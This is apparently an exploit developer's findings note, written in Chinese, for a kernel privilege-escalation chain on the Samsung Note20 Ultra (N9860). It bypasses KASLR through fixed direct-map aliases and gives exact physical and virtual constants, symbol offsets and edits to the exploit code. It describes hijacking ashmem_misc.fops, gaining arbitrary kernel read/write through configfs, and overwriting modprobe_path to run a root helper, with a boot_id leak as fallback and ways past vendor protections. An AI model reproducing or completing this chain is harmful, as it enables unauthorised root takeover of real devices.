# FINDINGS — Note20U slide 泄露并非必要：直映射旁路（2026-12-12）

> 承接 WRITEUP-N9860.md（写原语已打通，唯一卡点是 KASLR slide 泄露）。
> 本文给出一个**更宽的思路**：slide 泄露是被两个写错的常量制造出来的伪问题；
> 修正常量后，整条链可以全程走**固定直映射地址**，slide 完全不需要。

---

## 1. 一句话结论

WRITEUP 把卡点定性为「KASLR slide 泄露（0x8000 粒度随机）」，但用一台**已解锁 root 的 c2q 参考机**
（Aurora，`4.19.113-Stock-AuroraKernel`）读到 `/proc/iomem` 后证实：

- **`P0_PAGE_OFFSET` 写错了**：应该是 `0xffffffc000000000`（三星 39-bit 非标准布局），不是 k40/OPPO 的 `0xffffff8000000000`。
- **`P0_KERNEL_PHYS_LOAD` 写错了**：`_text` 的物理地址是 `0xa0260000`，不是假设的 `0x80080000`。
- **物理加载是固定的**：`CONFIG_RANDOMIZE_BASE=y` 但 `CONFIG_ARM64_RANDOMIZE_TEXT_OFFSET` 未开，只有虚拟地址 slide 随机；物理加载与直映射基址都不随开机变化。

所以「slide 泄露」是**红鲱鱼**：每个内核符号都有一个与 slide 无关的固定直映射别名。
写原语、fops 劫持、configfs ARW、modprobe_path 收尾，全都可以走直映射，**根本不需要泄露 slide**。

---

## 2. 证据链

### 2.1 解锁参考机的 /proc/iomem（关键）

```
a0002000-b00fffff : System RAM
  a0260000-a25dffff : Kernel code      ← _text 物理地址
  a25e0000-a2bdffff : reserved
  a2be0000-a44a7fff : Kernel data
```

- `Kernel code` 起点 `0xa0260000` 就是 `__pa_symbol(_text)`（`request_standard_resources()` 里
  `kernel_code.start = __pa_symbol(_text)`）。
- 自洽性校验：目标 vmlinux.elf 的 `init_task` 偏移 = `0x2baf9c0`，于是
  `phys(init_task) = 0xa0260000 + 0x2baf9c0 = 0xa2e0f9c0`，正好落在参考机 `Kernel data`
  `0xa2be0000..0xa44a7fff` 区间内 —— 公式成立。

### 2.2 目标 kernel.config

```
CONFIG_ARM64_VA_BITS=39
CONFIG_RANDOMIZE_BASE=y
CONFIG_RANDOMIZE_MODULE_REGION_FULL=y
# CONFIG_ARM64_RANDOMIZE_TEXT_OFFSET is not set   ← 物理加载固定，text_offset 不随机
CONFIG_KDP_CRED=y / CONFIG_KDP_NS=y / CONFIG_KDP_DMAP=y
CONFIG_HARDENED_USERCOPY=y
CONFIG_HARDENED_USERCOPY_FALLBACK=y
CONFIG_SECURITY_SELINUX_DEVELOP=y
```

### 2.3 目标 Image / 符号

- `boot.json`：`text_offset = 0x80000`（524288）。
- 参考机 Aurora kernel 的 Image 同样 `text_offset = 0x80000`（从 boot 分区读回验证）。
- 两个内核 text_offset 相同 + 同一台 c2q bootloader → 物理加载地址相同 → 目标机的
  `phys(_text)` 同样是 `0xa0260000`。
- `symbols.json` 已给齐 boot_id oracle 需要的偏移（见 §4）。

---

## 3. 直映射旁路公式

arm64 线性映射：`virt = phys - memstart_addr + PAGE_OFFSET`。

```
DIRECT_MAP_BASE (PAGE_OFFSET) = 0xffffffc000000000
P0_PHYS_OFFSET  (memstart)     = 0x80000000
P0_KERNEL_PHYS_LOAD (phys _text) = 0xa0260000
P0_KERNEL_PHYS_DELTA = 0xa0260000 - 0x80000000 = 0x20260000

direct_map(sym) = DIRECT_MAP_BASE + (0x20260000 + (sym - _text))
                = sym + PAD_OFFSET
其中 PAD_OFFSET = 0xffffffc000000000 + 0x20260000 - 0xffffff8008080000
               = 0x40181e0000   （常数，与 slide 无关）
```

`PAD_OFFSET` 是**常数**：任何 link-time 地址 `link`，`link + 0x40181e0000` 就是它的直映射别名。

### 3.1 已改代码（把 slide 换成直映射 delta）

现有 DBY 写原语里所有 `addr + kaslr_slide` 都自动生效，只需把 `kaslr_slide` 从 `0`
改成 `PAD_OFFSET`：

- `note20u/dby-n9860/const.h`：新增 `DIRECT_MAP_BASE / P0_PHYS_OFFSET / P0_KERNEL_PHYS_LOAD / PAD_OFFSET`。
- `note20u/dby-n9860/main.cpp`：`kaslr_slide = PAD_OFFSET;`（原来是 `0`）。
- `note20u/dby-n9860/prim/misc.cpp`：`check_addr` 里 `task_start/task_stop` 本来就是直映射地址，去掉错误的 `+ kaslr_slide`。
- `ghostlock-k40-419/src/targets/note20u-n9860/target.h`：修正 `P0_PAGE_OFFSET`、`P0_KERNEL_PHYS_LOAD`、`VMEMMAP_START`，并补全 boot_id oracle 的两个 slide 偏移。

改动后：
```
VICTIM / PAYLOAD / LOCK / INIT_TASK 全部 = 直映射地址（固定）
```

---

## 4. 两条可用路线（都不需要 slide）

### 路线 A（首选）：全程直映射，跳过 slide

```
写原语(direct_map VICTIM/PAYLOAD/LOCK/INIT_TASK)
  → 劫持 ashmem_misc.fops（direct_map 目标）
  → configfs ARW（direct_map 读写任意内核内存）
  → 写 modprobe_path = "/data/local/tmp/cve-2026-43499-root"（direct_map）
  → exec 一个 4 字节坏 binfmt 触发 request_module → 内核以 root 拉起 helper
```

### 路线 B（备选/校验）：直映射 boot_id oracle 泄露 slide

用写原语把 `&nfulnl_logger`（直映射别名）写进 `random_table.boot_id.data`（直映射别名），
读 `/proc/sys/kernel/random/boot_id` 泄露一个 slid 指针，反推 slide，再走滑址路径。

偏移（来自 `symbols.json`，已填入 target.h）：
```
SLIDE_NFULNL_LOGGER_OFF        = 0x02ba5ea8   (nfulnl_logger)
SLIDE_LOGGERS_0_1_OFF          = 0x02ba5dd0   (loggers[0][0] == nfulnl_logger - 0xd8，内容=&nfulnl_logger)
SLIDE_RANDOM_BOOT_ID_DATA_OFF  = 0x02c4d518   (random_table.boot_id.data 指针槽)
SLIDE_SYSCTL_BOOTID_OFF        = 0x03464cec
```

---

## 5. 风险与待验证

1. **KDP_DMAP 是否覆盖我们的目标**：KDP_DMAP 保护的是 KDP 注册页（cred / SELinux blob / 页表等），
   `modprobe_path`、`ashmem_misc.fops`、`random_table` 是普通 `.data`，大概率不受保护；
   但这是**未在真机验证**的假设。若直映射写 `.data` 被 KDP_DMAP 拦，则退回路线 B 泄露 slide 后走滑址。
2. **HARDENED_USERCOPY**：configfs ARW 走 `simple_read/write_from/to_buffer`，`_FALLBACK=y` 下对非 slab 地址会放行；仍需真机验证。
3. **DEFEX**：modprobe 拉起的 helper 路径可能被 DEFEX 拦；helper 放 `/data/local/tmp`，从 shell 域触发通常可行（README 已备）。
4. **物理加载地址是否需要真机复核**：`0xa0260000` 来自参考机（同 bootloader、同 text_offset），
   置信度高；最稳的确认是解锁机上再重启读一次 iomem（arm64 KASLR 只滑虚拟，物理不变）。
5. 每次真实开机只跑一次，`PANIC_ON_OOPS=y`。

---

## 6. 下一步建议

1. 重编 `dby-n9860`（已含 PAD_OFFSET 修改），先跑 `VERIFY2`（写 `uinput_misc.minor` 直映射别名），
   验证直映射写落点正确（`/dev/uinput` 应失效）。
2. 通过后走路线 A：用直映射地址劫持 `ashmem_misc.fops` → configfs ARW → `modprobe_path` 收尾。
3. 若直映射写被拦（KDP_DMAP），转路线 B 用 boot_id oracle 泄露 slide，再走滑址链。
